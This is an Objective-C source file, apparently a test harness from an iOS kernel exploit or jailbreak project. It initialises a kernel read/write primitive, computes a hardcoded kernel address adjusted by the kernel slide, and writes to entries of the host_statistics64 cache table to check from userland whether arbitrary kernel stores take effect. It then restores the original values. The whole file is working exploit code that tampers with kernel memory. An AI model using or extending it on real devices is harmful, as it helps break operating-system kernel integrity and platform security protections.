// Zero-panic store-landing test: change entry->count in the host_statistics64
// cache table and observe host_statistics64's returned count via userland.
#import "store_probe.h"
#import "krw.h"
#import <mach/mach.h>
#import <mach/host_info.h>
#import <sys/sysctl.h>

static void SPLog(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[sp] %@", line);
}

static NSString *SPFlavor(int flavor, uint32_t count) {
    uint32_t w[64] = {0};
    mach_msg_type_number_t c = count;
    kern_return_t kr = host_statistics64(mach_host_self(), flavor,
                                         (host_info64_t)w, &c);
    NSMutableString *s = [NSMutableString stringWithFormat:@"kr=0x%x n=%u", kr, (unsigned)c];
    if (kr == KERN_SUCCESS) {
        for (unsigned i = 0; i < c && i < 12; i++) [s appendFormat:@" %08x", w[i]];
    }
    return s;
}

static uint32_t SPQueryCount(int flavor, uint32_t req) {
    uint32_t w[64] = {0};
    mach_msg_type_number_t c = req;
    host_statistics64(mach_host_self(), flavor, (host_info64_t)w, &c);
    return c;
}

void StoreProbeStart(void (^finished)(BOOL ok, NSString *summary)) {
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *opt = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/enable_a15_krw_io"];
        [@"1" writeToFile:opt atomically:YES encoding:NSUTF8StringEncoding error:NULL];
        krw_probe_override_sink(0, 0);
        krw_probe_override_read_mode(0);
        krw_probe_override_carrier_route(0);
        krw_probe_override_ack_slot(0);
        krw_probe_override_ack_flavor(0);

        if (!krw_is_ready()) {
            SPLog(@"store probe: krw_init ...");
            int st = krw_init(^(NSString *l) { SPLog(@"%@", l); });
            if (st != KRWStatusOK) {
                NSString *m = [NSString stringWithFormat:@"init failed: %@", krw_last_error()];
                SPLog(@"%@", m);
                if (finished) finished(NO, m);
                return;
            }
        }
        KRWInfo info = krw_info();
        uint64_t slide = info.kernelSlide;
        uint64_t table = 0xfffffff00acec0c8ULL + slide;
        uint64_t slot7 = table + 7 * 0x28;
        uint64_t slot7CountField = slot7 + 0x20;

        // Warm the flavor-3 cache first so it is in the cached state.
        (void)SPFlavor(3, 16);
        uint32_t c0 = SPQueryCount(3, 16);

        // Test A: max64 on slot 7's count field from 4 -> 8.
        // If the store lands and the cache is used, returned count becomes >= 5 (up to 8).
        // If cache is refreshed instead, kernel's slow path may rewrite entry->count back to 4.
        int wA = krw_kmax64(slot7CountField, 8);
        uint32_t c1 = SPQueryCount(3, 16);
        NSString *fA = SPFlavor(3, 16);

        // Test B: kzero64 on slot 7's count field -> count becomes 0 (or slow path rewrites 4).
        int wB = krw_kzero64(slot7CountField);
        uint32_t c2 = SPQueryCount(3, 16);
        NSString *fB = SPFlavor(3, 16);

        // Test C: max64 to 32 on entry->count (16+ words would overlap past backing,
        // only read 16 words which is safe for static vm_statistics64 storage).
        // Instead test write to scratch: krw_info().reversibleScratchBase is not a syscall source.
        // Use flavor 1 (slot 3) count field: current 6 -> max64(10).
        uint64_t slot3CountField = table + 3 * 0x28 + 0x20;
        (void)SPFlavor(1, 32);
        uint32_t cF1a = SPQueryCount(1, 32);
        int wC = krw_kmax64(slot3CountField, 10);
        uint32_t cF1b = SPQueryCount(1, 32);

        SPLog(@"COUNTS flavor3 before=%u max64(8) w=%d after=%u; kzero64 w=%d after=%u",
              c0, wA, c1, wB, c2);
        SPLog(@"F3 after max64(8): %@", fA);
        SPLog(@"F3 after zero64:   %@", fB);
        SPLog(@"COUNTS flavor1 before=%u max64(10) w=%d after=%u", cF1a, wC, cF1b);

        // Restore slot 7 count to 4 and slot 3 to 6 via zero+max (4 and 6 exact values)
        krw_kzero64(slot7CountField);
        krw_kmax64(slot7CountField, 4);
        krw_kzero64(slot3CountField);
        krw_kmax64(slot3CountField, 6);
        uint32_t cRest7 = SPQueryCount(3, 16);
        uint32_t cRest3 = SPQueryCount(1, 32);
        SPLog(@"RESTORED counts: f3=%u f1=%u", cRest7, cRest3);

        BOOL landed = (c1 != c0) || (c2 != c1) || (cF1b != cF1a);
        NSString *summary = [NSString stringWithFormat:
            @"f3 count %u →(%d)→ %u →(zero %d)→ %u; f1 count %u → %u",
            c0, wA, c1, wB, c2, cF1a, cF1b];
        if (finished) finished(landed, summary);
    });
}
